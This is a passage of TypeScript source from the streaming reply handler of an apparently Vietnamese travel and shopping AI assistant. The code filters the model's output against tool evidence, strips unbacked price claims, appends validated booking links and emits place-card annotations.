    const groundedRecs = (EMIT_TAPPY_PLACES && collector?.placesRecommendations?.length)
      ? recommendationsGroundedInProse(
        withResolvedPhotos(collector.placesRecommendations, places),
        places,
        prose,
      )
      : []
    const placesSuffix = groundedRecs.length > 0 ? `\n\n${renderPlacesMarker(groundedRecs)}` : ''
    // With the server authoring the CTA, the model's block is removed from the
    // prose before anything is appended; without the flag, `prose` is untouched.
    // F-043 risk-first backstop (buffered path). The live path runs the same function on the
    // finish frame. Fixed text only; see `riskBackstop.ts`.
    gt('fallback_narration_tidy', gated.text, groundedProse)
    // CONSULTATIVE_IN_AGENT: several emitters (the model, the figure line, the gate) can each say "not verified"; the reply keeps the first.
    // …and the generic closing invitation ("Nếu bạn thích mình có thể gợi ý thêm") is dropped (closingInvite.ts).
    // (CONSULT_V3 keeps this step: it drops only a GENERIC last-sentence invitation; a specific decision question is not generic and stays.)
    const ctaOwnedProseBase = collector?.consultative === true ? stripClosingInvite(dedupeCaveats(stripOrphanSourceLabels(riskBackstopped(serverCta ? stripModelCta(prose) : prose)))) : riskBackstopped(serverCta ? stripModelCta(prose) : prose)
    gt('risk_backstop', serverCta ? stripModelCta(prose) : prose, ctaOwnedProseBase)
    // A3 (2026-10-02): the code-built block of the «only another model found» turn (wrongModel.ts): its sentence, then one search link per marketplace
    // (hosts and grammars from the CCP registry via buildShoppingLinks), each line through the sanitiser and the label escaper like every other site.
    // CONSULTATIVE_IN_AGENT: "chỉ đường tới <a place the turn retrieved>" with no place card → the same Directions link as the card button, code-built
    // (directionsAppendix.ts). First appendix wins, so the A3 block keeps priority; only when the user asked for directions and the row is verified.
    if (collector?.consultative && !collector.appendix && groundedRecs.length === 0) {
      const d = directionsAppendix({ userText: (collector.userTexts ?? [userText]).slice(-1)[0] ?? userText, rows: places as ReadonlyArray<{ name?: string; address?: string; place_id?: string }>, lang })
      if (d) { collector.setAppendix(d); console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'directions_appendix', links: d.links.length })) }
    }
    // CONSULTATIVE_IN_AGENT: a product answer with prices but no shopping card and no purchase link (round 9: the deep merchant links were refused as
    // shallow Google redirects) → one marketplace SEARCH link per registry marketplace for the keyword the model searched (productSearchAppendix).
    if (collector?.consultative && !collector.appendix && productQueries.length > 0) {
      const p = productSearchAppendix({ userText: (collector.userTexts ?? [userText]).slice(-1)[0] ?? userText, searchedQuery: productQueries[0], cardCarriesLinks: !!collector.shoppingMarker, lang })
      if (p) { collector.setAppendix(p); console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'product_search_appendix', links: p.links.length })) }
    }
    const appendixLines = collector?.appendix ? collector.appendix.links.map(l => `- [${escapeMarkdownLabel(l.name)}](${sanitizeUrlForMarkdown(l.url)})`) : []
    const ctaSuffix = serverCta ? `\n\n${serverCta}` : ''
    // Round 32 (CONSULTATIVE_IN_AGENT): the reply may only point at prices and buttons the FINAL output has — after the card decision, the appendix and the system links —
    // and a coach reply names operators and kinds of fare for what the rows show. Identity (the same string) without the flag.
    // Live 2026-10-12 (hotel): "các mức tham khảo đi kèm …" and "nút đặt phòng bên dưới" after the engine's cards were cleared and the tool had returned no price at all.
    // Round 42 round 3 (PRICE-DATE-01, both flags): a "từ" coach fare no row dates, tied to a date in the reply, is labelled and followed by one
    // "not verified for that date" sentence (coachFares.labelUndatedFareDates). Identity without coach rows.
    const dateChecked = (text: string): string => {
      const r = labelUndatedFareDates(text, coachRows, lang)
      if (r.labelled) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'coach_fare_date', labelled: r.labelled }))
      gt('coach_fare_date', text, r.text)
      return r.text
    }
    const shapeFinalProse = (raw: string): string => {
      // N5 rest (30/10): on one brain the coach-fare rewrite and its "not verified for that date" sentence are not added; the model writes from the rows.
      if (collector?.oneBrain === true) return raw
      if (!(collector?.consultative === true && collector.agentMode)) {
        // Round 42 round 3 (RANGE-27-33, rule R-C1, Huy 2026-10-13): the coach range step runs on this path too; the operator rule stays flag-on only.
        const split = coachRows.length > 0 ? splitCoachRanges(raw, coachRows, lang) : null
        if (split?.changes.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'coach_fares', changes: split.changes }))
        const splitText = split?.changes.length ? split.text : raw
        gt('coach_fares', raw, splitText)
        return dateChecked(splitText)
      }
      const offerChecked = dropUnbackedOfferClaims(raw, {
        hasPriceData: figuresIn(raw.split('\n').filter(l => !/^\s*(?:nguồn|sources?)\b/i.test(l)).join('\n')).length > 0 || !!collector.shoppingMarker || viewHasPrice(placesView),
        hasAction: appendixLines.length > 0 || systemLinks.length > 0 || !!collector.shoppingMarker || !!placesSuffix || !!ctaSuffix || !!placesView || hasPressableLink(raw),
        lang,
      })
      if (offerChecked.removed.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'unbacked_offer_claim', removed: offerChecked.removed.map(r => r.kind) }))
      const afterOffer = offerChecked.removed.length ? offerChecked.text : raw
      gt('unbacked_offer_claim', raw, afterOffer)
      // coach: "tùy nhà xe" only when the rows name two operators; a range whose ends are different kinds of price is written as two named figures.
      const coachShaped = coachRows.length > 0 ? shapeCoachReply(afterOffer, coachRows, lang) : null
      if (coachShaped?.changes.length) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'coach_fares', changes: coachShaped.changes }))
      const shaped = coachShaped?.changes.length ? coachShaped.text : afterOffer
      gt('coach_fares', afterOffer, shaped)
      return dateChecked(shaped)
    }
    const ctaOwnedProse = shapeFinalProse(collector?.appendix
      ? insertBeforeMarkers(ctaOwnedProseBase, [collector.appendix.text, appendixLines.join('\n')].filter(Boolean).join('\n\n'))
      : ctaOwnedProseBase)
    /**
     * Route / event / film handoffs the platform resolved (`_tappy_commerce`) reach the user through
     * the prose — and the model does not always copy them (Final local live UAT, 14 Sep 2026: "đã
     * tìm được link Traveloka" with no link). When NONE of the system's validated URLs made it into
     * the prose, the system appends them itself, the way it injects order links under a venue:
     * validated links, never the model's, never composed here.
     */
    const missingSystemLinks = systemLinks.filter(l => !prose.includes(l.url))
    // "Official" is for a provider's own URL. A tracked affiliate / deeplink (the signed `/go/at` redirect, or the affiliate network's host) is a
    // PARTNER link and is labelled as one.
    const partnerLinks = missingSystemLinks.some(l => /\/go\/at\b/.test(l.url) || /\/\/go\.isclix\.com\//.test(l.url))
    const linksLabel = partnerLinks
      ? (lang === 'vi' ? '🔗 Liên kết đối tác:' : '🔗 Partner links:')
      : (lang === 'vi' ? '🔗 Liên kết chính thức:' : '🔗 Official links:')
    // 18/11 (owner: the booking platform first and 2-3 others beside it, for fairness): on one brain the platform links the answer does not carry yet are added even when the model
    // already linked one of them in its own sentence (a hotel answer that linked Agoda inline lost every other platform's link: the row was all-or-nothing).
    const linkMd = (l: { name: string; url: string }) => `[${escapeMarkdownLabel(l.name)}](${sanitizeUrlForMarkdown(l.url)})`
    const systemLinksSuffix = systemLinks.length > 0 && (missingSystemLinks.length === systemLinks.length || (collector?.oneBrain === true && missingSystemLinks.length > 0))
      ? `\n\n${collector?.oneBrain === true
        // 20/11 (owner): Agoda / Vexere / Lazada on their own line, every other platform under "Tham khảo thêm"
        ? systemLinkLines(missingSystemLinks, { main: linksLabel, more: lang === 'vi' ? '📎 Tham khảo thêm:' : '📎 More options:' }, linkMd)
        : `${linksLabel} ${missingSystemLinks.map(linkMd).join(' · ')}`}`
      : ''
    // Phase 7 2B/2C: a flight / film fact no approved source returns is said to be unverified for exactly the dimension the user asked
    // (fare, flight times, flight status, showtime, ticket price) — the system's sentence leads unless the reply already says it.
    const fareLead0 = verificationLead({ flight: flightFareUnverified, movie: movieFactsUnverified, userText, prose: ctaOwnedProse, lang })
    // CONSULTATIVE_IN_AGENT: the lead is dropped when the prose already carries a "not verified" sentence (the lead would be its twin).
    // (audit trace, Snow Crash / flight turn 2026-10-11: the model's own "Chưa xác minh được giá vé …" and the code lead "Giá vé hiện chưa xác minh được …" stood
    // back to back — the lead's `alreadySaid` wants "giá" BEFORE "chưa xác minh" and the model's sentence is > 160 characters, so neither dedupe saw it.)
    // N5 rest (30/10): no code-written lead on one brain - the model states what it could not confirm (oneBrain.ts).
    const fareLead = fareLead0 && (collector?.oneBrain === true || (collector?.consultative === true && (admitsUnverified(ctaOwnedProse) || dedupeCaveats(`${fareLead0}${ctaOwnedProse}`).length < `${fareLead0}${ctaOwnedProse}`.length))) ? '' : fareLead0
    // CONSULT_ONE_BRAIN (31/10): the option cards ride in the message after every link guard (server-only block; its links checked against this turn's).
    const optionsSuffix = collector?.oneBrain === true ? renderOptionsMedia(collector.optionsBlock, allowedUrls) : ''
    const finalText = `${fareLead}${ctaOwnedProse}${systemLinksSuffix}${markerSuffix}${placesSuffix}${ctaSuffix}${optionsSuffix}`
    if (fareLead) gt('verification_lead', ctaOwnedProse, `${fareLead}${ctaOwnedProse}`)
    legacyTrace?.turn()
    finalReplyText = finalText
    // Record which candidates this reply actually named — the only reliable
    // answer to "which ones did the user see?".
    const seenIn = normalizeVN(finalText.toLowerCase())
    presentedNames = [
      ...places.map(p => p.name || ''),
      ...productRecords.map(r => (r.title || '').split(' - ')[0]),
    ].filter(n => n.trim() && seenIn.includes(normalizeVN(n.trim().toLowerCase())))
    // Held candidates count too, and on a reuse turn they are the ONLY source —
    // nothing was searched, so `places` and `productRecords` are both empty.
    // A candidate is presented only if its name appears in the text the user
    // actually read; being in the pool, or considered by ranking, is not enough.
    presentedIds = namedHeldIds(finalText)
    cardOrder = (lunaRanked ? lunaFold() : namedOnlyCards ? namedOnlyCards : renderedFoldNames(collector?.placesRecommendations ?? [], mainText, collector?.consultBrief === true)) ?? []
    // The gate removed these, so the detector can no longer see them in
    // `finalText`. Both are kept: the gate's own record is what shipped, and the
    // detector still runs as defence in depth against a shape the gate missed.
    ungroundedNames = [...new Set([
      ...gated.suppressed,
      ...ungroundedNamesIn(finalText, places, productRecords, seed?.heldCandidates ?? []),
    ])]
    // What still needs sending. When the decision already went out after the
    // tool result, only the prose is left — re-sending the marker here would
    // put a second copy in the message text and render a duplicate card.
    // The SHOPPING marker is the only thing the early send delivered, so it is the only thing
    // subtracted here. `placesSuffix` has not been sent by anyone and must still ride out, or a
    // turn that searched both places and products would lose its place cards entirely.
    const outText = earlyShoppingMarkerSent ? `${prose}${placesSuffix}${optionsSuffix}` : finalText
    // After an early marker the client receives the marker, then `outText`, not `finalText` (which also holds the appendix, system links,
    // CTA suffix and fare lead that this branch does not send). The stored reply follows what was SENT.
    if (earlyShoppingMarkerSent) finalReplyText = `${earlyMarkerSentText}${outText}`
    // A5-P1: whatever was already released early must not be sent a second time. The released
    // prefix is money-free whole sentences taken from before any place tool, so neither the guard
    // (which only removes sentences carrying a money claim) nor the photo injector (which writes
    // around place names, all of which arrive after the tool) rewrites it — `outText` still starts
    // with it, UP TO WHITESPACE: `stripModelScaffolding` folds trailing spaces before a line
    // break and trims the end, and the released bytes were not normalised. A byte-exact
    // `startsWith` therefore failed on a reply whose model text had one trailing space before
    // "\n", and the belt re-sent the ENTIRE reply — the whole-reply duplicate of Phase 7 (golden
    // set T1 turn 3; the owner's screenshot). `alignReleasedPrefix` compares whitespace runs as
    // equal and nothing else. The belt stays for the case the guard proof says cannot happen —
    // repeating text is a better failure than silently dropping the reply — but it is now logged,
    // so a recurrence is a measured event rather than a screenshot.
    const releasedEnd = flushedSent ? alignReleasedPrefix(outText, flushedSent) : 0
    if (flushedSent && releasedEnd === null) {
      console.warn(JSON.stringify({ type: 'tappyai_guard', guard: 'progressive_flush', kind: 'released_prefix_mismatch', released_chars: flushedSent.length, settled_chars: outText.length }))
    }
    const agentViolation = agentSettle(outText, releasedEnd, controller)
    const send = releasedEnd === null ? outText : outText.slice(releasedEnd)
    uatTrace('final_out', send)
    if (send && !agentViolation) controller.enqueue(encoder.encode('0:' + JSON.stringify(send) + '\n'))

    /**
     * The place decision, as a message ANNOTATION rather than as text.
     *
     * 🚨 EMITTED HERE, AFTER THE PROSE, AND EXACTLY ONCE. This is the only point
     * at which the turn is finished: photos have resolved (they resolve late,
     * inside this filter), the grounding gate has already removed anything
     * ungrounded, and the text the user will read is settled. Sending earlier
     * would ship a card for a place the gate then deleted from the reply.
     *
     * It is an `8:` frame, not text: nothing here can leak into the message body,
     * TTS, copy or a native client - Android reads only `0:` and iOS treats an
     * unknown prefix as `.unknown`. It is also never persisted, which is what
     * keeps the payload compliant where the durable marker is not. See
     * `EMIT_PLACES_ANNOTATION`.
     */
    // `null` when the engine did not choose - flights, transport, a turn with too
    // few candidates. No card is the honest answer there, and the prose then keeps
    // its injected links because nothing else is going to carry them.
    if (placesView) controller.enqueue(encoder.encode('8:' + JSON.stringify([placesView]) + '\n'))
    /**
     * POST-UAT B5 (UAT-13 / 15 / 21 / 24 / 25, 2026-10-09): THE PRELIMINARY SET OUTLIVED THE DECISION. The engine's unranked rows go
     * out at the tool result (`preliminary`) so the card area fills while Luna writes; when Luna then decided NONE of them fits (or the
     * turn ended with no card for any other reason), nothing replaced that frame and the client kept painting "Tất cả (8)" — eight
     * OpenStreetMap rows under a question about one museum's hours. The decision now always closes the preliminary: no card ⇒ an
     * explicit `cleared` frame, and the client drops the view. A turn that never sent a preliminary sends nothing (unchanged).
     */
    else if (preliminaryCardsSent) {
      controller.enqueue(encoder.encode('8:' + JSON.stringify([{ kind: 'tappy.places.v1', v: 1, items: [], cleared: true }]) + '\n'))
      console.log(JSON.stringify({ type: 'tappyai_cards_cleared', reason: lunaRanked ? 'luna_none' : 'no_decision_card' }))
    }
    // CONSULT_PRESENT_BLOCKS (default OFF: the collector never carries a declaration): the blocks the model declared, already checked against the turn, as one live annotation after the
    // prose. Like the places view it is an `8:` frame: not in the text, not stored, ignored by a client that does not know it.
    if (collector?.oneBrain === true && collector.presentation && !agentViolation) {
      const sent = await verifiedPresentation(collector)
      if (sent) {
        collector.sentPresentation = { presentation: sent, links: collector.presentationLinks ?? {} }
        controller.enqueue(encoder.encode('8:' + JSON.stringify([presentationAnnotation(sent, collector.presentationLinks)]) + '\n'))
        console.log(JSON.stringify({ type: 'tappyai_present_blocks', blocks: sent.blocks.map(b => b.type) }))
      }
    }
  }

  const transform = new TransformStream<any, any>({
    async transform(chunk, controller) {
      lineRemainder += decoder.decode(chunk, { stream: true })
      const lines = lineRemainder.split('\n')
      lineRemainder = lines.pop() ?? ''

      for (const line of lines) {
        captureRaw(line)
        if (line.startsWith('0:')) {
          // B12 — the step boundary. Only ever inserted BETWEEN two pieces of model speech:
          // nothing is added before the first word, after a tool that the model does not follow
          // up on, or when the model already ended its preamble with a newline of its own.
          const needsBreak = (): boolean =>
            awaitingPostToolText && assistantSoFar.length > 0 && !/\s$/.test(assistantSoFar)

          if (bufferMode) {
            if (needsBreak()) { mainText += '\n\n'; assistantSoFar += '\n\n' }
            awaitingPostToolText = false
            try {
              const delta = JSON.parse(line.slice(2)) as string
              uatTrace('chunk_in', delta)
              // a spaced marker ("[ FOLLOWUPS ]") is repaired in the part not released yet (canonicalMarkers); the released prefix is never rewritten
              const released = mainText.startsWith(flushedText) ? flushedText : ''
              mainText = released + canonicalMarkers(mainText.slice(released.length) + delta)
              assistantSoFar += delta
            } catch { /* skip malformed */ }
            // A5-P1: release the part that the guard provably cannot touch, instead of making the
            // user wait for the whole reply. Only before a place tool — see `progressive`.
            if (progressive && !placeToolSeen) {
              const point = egressPoint(safeFlushPoint(mainText, false, !!collector?.consultative))
              if (point > flushedText.length) {
                const slice = unemphasizeLinks(egressSlice(mainText.slice(flushedText.length, point)))
                flushedText = mainText.slice(0, point)
                flushedSent += slice
                uatTrace('flush_out', slice)
                controller.enqueue(encoder.encode('0:' + JSON.stringify(slice) + '\n'))
              }
            } else if (agentFlushEligible()) {
              // C2 P2 · agent SafeFlush: only provable whole paragraphs, and never one the leak rule flags (the released text must stay clean)
              const leakOk = (s: string) => !collector?.leakCheck || !collector.leakCheck(s).leak
              const point = egressPoint(agentSafeFlushPoint(mainText, leakOk))
              if (agentFlushMode === 'live' && point > flushedText.length) {
                const slice = unemphasizeLinks(egressSlice(mainText.slice(flushedText.length, point)))
                flushedText = mainText.slice(0, point)
                flushedSent += slice
                agentFlushReleased = true
                uatTrace('flush_out', slice)
                controller.enqueue(encoder.encode('0:' + JSON.stringify(slice) + '\n'))
              } else if (agentFlushMode === 'shadow' && point > shadowReleased.length) {
                shadowReleased = unemphasizeLinks(egressSlice(mainText.slice(0, point)))
              }
            }
            // the rest stays buffered — re-emitted (repositioned) at 'd:'
          } else {
            // Live path (intro / chitchat — no place tool ran, so nothing is
            // buffered). Strip whole scaffolding tags that land inside a single
            // delta. A tag split ACROSS deltas still gets through here: holding
            // bytes back to reassemble it would buffer the live stream, which
            // StreamingNotBufferedByLoggingTest exists to prevent. The buffered
            // path below — which covers every tool turn, and every leak actually
            // observed — sanitises the complete text instead.
            // Same boundary on the live path. A non-place tool (weather, gold price, news) leaves
            // bufferMode false, so its turn streams straight through and would run the two steps
            // together exactly the same way. The break is emitted as its own frame so the live
            // stream keeps its timing — nothing is held back.
            if (needsBreak()) emitLive(controller, '\n\n')
            awaitingPostToolText = false

            let out = line
            if (line.indexOf('<') !== -1) {
              try {
                const cleaned = stripModelScaffolding(JSON.parse(line.slice(2)) as string)
                out = '0:' + JSON.stringify(cleaned)
              } catch { /* malformed delta — forward untouched */ }
            }
            // Keep a copy of what went out, so presentation tracking works on turns where no tool
            // ran. `emitLive` appends to `liveText` and releases everything P3-F2/F4 can prove is
            // safe, which on a turn with no link/image token is the whole delta — same bytes, same
            // frame, same timing as before the guard existed.
            let delta: string | null = null
            try {
              delta = JSON.parse(out.slice(2)) as string
            } catch { /* malformed delta — forward untouched */ }
            if (delta === null) controller.enqueue(encoder.encode(out + '\n'))
            else emitLive(controller, delta)
          }
        } else if (line.startsWith('9:')) {
          try {
            const call = JSON.parse(line.slice(2)) as { toolCallId?: string; toolName?: string; args?: { query?: string; destination?: string; location?: string } }
            if (call.toolCallId && call.toolName) toolNameByCallId.set(call.toolCallId, call.toolName)
            // the route and day a dated tool call asked for: a repeat of the same ask must not wipe the link the first call found (systemLinkSupersede.ts)
            if (call.toolCallId && call.toolName && DATED_LINK_TOOLS.has(call.toolName)) {
              const a = (call.args ?? {}) as Record<string, unknown>
              const norm = (v: unknown) => (typeof v === 'string' ? v.normalize('NFD').replace(/[̀-ͯ]/g, '').toLowerCase().replace(/\s+/g, ' ').trim() : '')
              askByCallId.set(call.toolCallId, [call.toolName, norm(a.origin), norm(a.destination), norm(a.date ?? a.departDate ?? a.depart_date), norm(a.returnDate ?? a.return_date)].join('|'))
            }
            anyToolCalled = true
            // CONSULT_ONE_BRAIN: a present_plan turn is rebuilt at the end (the plan block is appended before the plan guards).
            if ((call.toolName === 'present_plan' || call.toolName === 'present_options') && collector?.oneBrain) bufferMode = true
            // CONSULT_ONE_BRAIN (P0-3): a fare / hotel / transport tool call holds the answer for the travel guard, whatever words the question used.
            if (call.toolName && TRAVEL_TOOLS.has(call.toolName) && collector?.oneBrain) bufferMode = true
            if (collector?.planTurn) {
              const d = call.toolName === 'get_trip_data' ? call.args?.destination : call.toolName && PLACE_TOOLS.has(call.toolName) ? call.args?.location : undefined
              if (typeof d === 'string' && d.trim() && (call.toolName === 'get_trip_data' || !planDestination)) planDestination = d.trim().slice(0, 60)
            }
            if (call.toolName && PLACE_TOOLS.has(call.toolName)) {
              // The pre-tool segment is now COMPLETE, so its final sentence is a real sentence end
              // and may be released — the usual "the last one might still be arriving" caution no
              // longer applies. Without this the common "one opening sentence, then the tool" shape
              // released nothing and the user still stared at ~13.6s of blank screen.
              if (progressive && !placeToolSeen) {
                const point = egressPoint(safeFlushPoint(mainText, true, !!collector?.consultative))
                if (point > flushedText.length) {
                  const slice = unemphasizeLinks(egressSlice(mainText.slice(flushedText.length, point)))
                  flushedText = mainText.slice(0, point)
                  flushedSent += slice
                  controller.enqueue(encoder.encode('0:' + JSON.stringify(slice) + '\n'))
                }
              }
              bufferMode = true
              placeToolSeen = true
            }
            // C3-B.10: the money guard needs to know WHAT was asked for. The
            // tool's own query is the only deterministic source — and it is what
            // distinguishes "đệm tai cho WH-1000XM5" (an accessory request,
            // where an accessory price is correct) from "WH-1000XM5".
            // De-duplicated: with the pre-search seed a query can arrive twice — once seeded,
            // once live — and the money guard treats a repeated query as a second entity.
            if (call.toolName) gateTools.push(call.toolName)
            if (call.toolName === 'search_products' && call.args?.query && !productQueries.includes(call.args.query)) {
              productQueries.push(call.args.query)
            }
          } catch { /* ignore */ }
          controller.enqueue(encoder.encode(line + '\n'))
        } else if (line.startsWith('a:')) {
          // P3-F4. Harvest from the RAW frame, before any typed parse: every tool has its own
          // result shape (search_url, booking_links, price_search_results[].link, order_links…),
          // and a per-shape reader would miss the next one — failing CLOSED into deleting a
          // legitimate link. Scanning the JSON text catches all of them.
          for (const u of extractUrls(line)) allowUrl(u)
          // WS2 final: every tool result of an agent turn is evidence the No-Fabrication Gate may check a claim against (bounded).
          if (collector?.semanticRanking && gateCorpus.length < 120) gateCorpus.push(line.slice(2, 2 + 120_000))
          if (collector?.semanticRanking && agedFramePrices.length + freshFramePrices.length < 800) { const fp = classifyFramePrices(line.slice(2)); agedFramePrices.push(...fp.aged); freshFramePrices.push(...fp.fresh) }
          try {
            const res = JSON.parse(line.slice(2)) as {
              toolCallId?: string
              result?: {
                results?: PlaceLike[]
                search_results?: SearchResultLike[]
                /** Structured /shopping records — the spec guard's evidence. */
                shopping_results?: Array<{ title?: string; weightKg?: number; batteryHours?: number }>
                /** Food/spa price snippets (title/link/snippet) — A5 evidence: a price
                 *  the reply states must trace to one of these, else it's fabricated. */
                price_search_results?: Array<{ title?: string; snippet?: string; link?: string; evidence_scope?: string; evidence_about?: string }>
                travel_editorial?: Array<{ title?: string; summary?: string; extract?: string }>
                /** Direct ordering pages, each attributed to the place its own text named. */
                order_search_results?: Array<{ evidence_scope?: string; evidence_about?: string }>
                /** The tool's own verdict on retrieval — see `PlaceSearchStatus`. */
                place_search_status?: PlaceSearchStatus
              }
            }
            const toolName = res.toolCallId ? toolNameByCallId.get(res.toolCallId) : undefined
            if (collector?.consultative === true && collector.agentMode) collectSearchRows(res.result, searchRows)
            collectSearchRows(res.result, rangeRows)
            // Round 42 round 3: coach rows are read on both flags (PRICE-DATE-01 runs on both); the flag-only steps still check the flag themselves.
            if (toolName === 'get_transport_options') collectSearchRows({ results: (res.result as { bus_search_results?: unknown } | undefined)?.bus_search_results }, coachRows)
            const filmList = (res.result as { _tappy_films?: { titles?: unknown } } | undefined)?._tappy_films?.titles
            if (toolName === 'get_flight_prices' && (res.result as { fare_status?: unknown } | undefined)?.fare_status === 'not_verified') flightFareUnverified = true
            if (toolName === 'get_movie_showtimes') { const m = (res.result as { _tappy_movie?: { showtimes?: unknown; ticketPrice?: unknown } } | undefined)?._tappy_movie; if (m && m.showtimes == null && m.ticketPrice == null) movieFactsUnverified = true }
            if (Array.isArray(filmList)) for (const t of filmList) if (typeof t === 'string' && t) filmTitlesSeen.push(t)
            // CCP route / event / film projections (`_tappy_commerce` marks them): every URL the
            // platform validated for this turn, so the ticket guard can tell a system link from a claim.
            const hasCommerce = !!res.result && Array.isArray((res.result as { _tappy_commerce?: unknown })._tappy_commerce)
            // 03/11: a later fare / coach search of the same turn REPLACES the links of the earlier one (systemLinkSupersede.ts): the buttons carry
            // the dates of the search the answer is about, never of one the model abandoned.
            if (hasCommerce || (toolName && DATED_LINK_TOOLS.has(toolName))) {
              const found: SystemLink[] = []
              if (hasCommerce) {
                const r = res.result as { booking_links?: Array<{ url?: string; _partnerSet?: boolean }>; event_links?: Array<{ url?: string }>; film_links?: Array<{ url?: string }>; product_links?: Array<{ url?: string }>; vexere_link?: string; train_booking_link?: string }
                // 17/11: a coach / train result whose row the platform already assembled (Vexere first, then the other platforms: `_partnerSet`) is shown as assembled — the two single Vexere fields would only re-add what the turn did not ask for.
                const rowAssembled = (r.booking_links ?? []).some(l => l?._partnerSet === true) && (typeof r.vexere_link === 'string' || typeof r.train_booking_link === 'string')
                for (const l of [...(r.booking_links ?? []), ...(r.event_links ?? []), ...(r.film_links ?? []), ...(r.product_links ?? [])] as Array<{ name?: string; platform?: string; url?: string }>) {
                  if (typeof l?.url !== 'string') continue
                  found.push({ name: [l.name, l.platform].filter(Boolean).join(' · ') || l.url, url: l.url })
                }
                if (!rowAssembled && typeof r.vexere_link === 'string') found.push({ name: 'Vexere', url: r.vexere_link })
                if (!rowAssembled && typeof r.train_booking_link === 'string') found.push({ name: 'Vexere', url: r.train_booking_link })
              }
              systemLinkLedger.record(toolName ?? 'unknown', found, res.toolCallId ? askByCallId.get(res.toolCallId) : undefined)
              systemLinks.length = 0
              systemLinkUrls.clear()
              for (const l of systemLinkLedger.links()) { systemLinkUrls.add(l.url); systemLinks.push(l) }
            }
            // Same rows, two more kinds of evidence — see placeClaimGuard. Shared with the hotel
            // branch below: a Serper `/maps` hotel row carries the same fields as a place row.
            const readRowEvidence = (row: Record<string, unknown>) => {
              // 🚨 THE RATING EVIDENCE WAS ALWAYS EMPTY. The Google and Serper rows carry the
              // number as `rating_value` (`google_rating` is the FORMATTED STRING the prompt
              // reads), so `row.rating ?? row.google_rating` was never a number and
              // `ratingsByEntity` stayed empty on every real turn. Nobody noticed because v1
              // never read "4.9⭐" as a score; the G1 replay on the 2026-09-17 capture did
              // (15/15 turns, `ratingsByEntity: {}` beside a full `reviewCountsByEntity`).
              const rating = typeof row.rating_value === 'number' ? row.rating_value : (row.rating ?? row.google_rating)
              const rowName = typeof row.name === 'string' ? row.name : ''
              if (rowName) snippetPlaceNames.push(rowName)
              // Wave 3 (W1): a place's own website is where the amounts on a page of that host belong (see placeSiteHosts)
              if (rowName) { const site = hostOfUrl(row.website_uri ?? row.website); if (site && placeSiteHosts.size < 60) placeSiteHosts.set(site, rowName) }
              if (typeof rating === 'number') placeRatings.push(rating)
              // The same facts, keyed by the venue they actually describe.
              if (rowName && typeof rating === 'number') {
                ratingsByEntity.set(rowName, [...(ratingsByEntity.get(rowName) ?? []), rating])
              }
              if (rowName && typeof row.rating_count === 'number') {
                reviewCountsByEntity.set(rowName, [...(reviewCountsByEntity.get(rowName) ?? []), row.rating_count])
              }
              if (rowName && typeof row.website_uri === 'string' && isDirectTicketUrl(row.website_uri)) {
                ticketablePlaces.add(rowName)
              }
              if (rowName && typeof row.phone === 'string' && row.phone) {
                phonesByEntity.set(rowName, [...(phonesByEntity.get(rowName) ?? []), row.phone])
              }
              if (rowName && typeof row.opening_hours === 'string' && row.opening_hours && !hoursByEntity.has(rowName)) {
                hoursByEntity.set(rowName, row.opening_hours)
              }
              if (rowName && typeof row.address === 'string' && row.address && !addressesByEntity.has(rowName)) {
                addressesByEntity.set(rowName, row.address)
              }
              // Consultative V1: the row's own category text is evidence for category-level
              // attributes — "Khu vui chơi trẻ em" IS kid-friendly (measured E8: the heads-up
              // said no evidence of kids for a children's playground).
              if (rowName) {
                const cat = [rowName, row.type, row.amenity, row.cuisine, ...(Array.isArray(row.types) ? row.types : [])].filter((x): x is string => typeof x === 'string' && x.length > 0).join(' · ')
                if (cat) placeEntityTexts.set(rowName, [...(placeEntityTexts.get(rowName) ?? []), cat])
              }
              if (rowName && !priceBandsByEntity.has(rowName)) {
                const band = bandFromRow(row)
                if (band) priceBandsByEntity.set(rowName, band)
              }
              // Phase 7 group 3: the constraint filter marked this row as unpriced under a stated
              // budget — a "fits the budget" phrase about it is unsupported (budgetFitGuard).
              if (rowName && row._tappy_price_unconfirmed === true) unpricedRowNames.add(rowName)
              if (typeof row.distance_km === 'number') placeDistancesKm.push(row.distance_km)
              for (const k of ['snippet', 'address', 'opening_hours']) {
                if (typeof row[k] === 'string') placeTexts.push(row[k] as string)
              }
              // E1: the week's hours are evidence too — a reply may state Friday's closing time today.
              if (row.opening_hours_week && typeof row.opening_hours_week === 'object') {
                for (const v of Object.values(row.opening_hours_week as Record<string, unknown>)) if (typeof v === 'string') placeTexts.push(v)
                if (rowName && !weekByEntity.has(rowName)) weekByEntity.set(rowName, row.opening_hours_week as Record<string, string>)
              }
            }
            let newPlaces: PlaceLike[] = []
            // Wave 3 (W4, CONSULT_DETERMINISTIC_MATH): a figure the exact calculator returned this turn (its result, its rounded forms, each step's result) is the turn's OWN evidence, like a figure a snippet carried:
            // the snippet-price boundary must not cut the answer's arithmetic. Only a successful `calculate` result counts; the tool exists only with the flag on, so this is inert otherwise.
            if (toolName === 'calculate') { if (calcResults.length < 40) calcResults.push((res as { result?: unknown }).result) }
            else if (toolName !== undefined && groundNums.length < 20_000) groundNums.push(...numbersInText(line.slice(2, 2 + 120_000), 800))
            if (toolName === 'read_page' && pageNums.length < 5000) { pageNums.push(...pageFigures((res as { result?: unknown }).result)); if (pageEvidenceTexts.length < 60) pageEvidenceTexts.push(...pageTexts((res as { result?: unknown }).result))
              for (const p of ((res as { result?: { pages?: unknown } }).result?.pages as Array<{ url?: unknown }> | undefined) ?? []) { const host = hostOfUrl(p?.url); if (host && pageFiguresByHost.size < 30) pageFiguresByHost.set(host, [...(pageFiguresByHost.get(host) ?? []), ...pageFigures({ pages: [p] })]) } }
            // CONSULT_ONE_BRAIN (29/10): a web_search that opened pages (S6 `pages_read`, and its follow-up's) carries the same page objects a
            // read_page result does — the pages the model READ. They are this turn's evidence too (a train's fare and departure on the Vexere page
            // were cut as invented, measured 29/10: 11 of 16 amounts). One-brain only, so the default path is unchanged.
            if (collector?.oneBrain === true && toolName === 'web_search' && pageNums.length < 5000) {
              const r = (res as { result?: { pages_read?: unknown; follow_up?: { pages_read?: unknown } } }).result
              for (const pages of [r?.pages_read, r?.follow_up?.pages_read]) {
                if (!Array.isArray(pages)) continue
                pageNums.push(...pageFigures({ pages }))
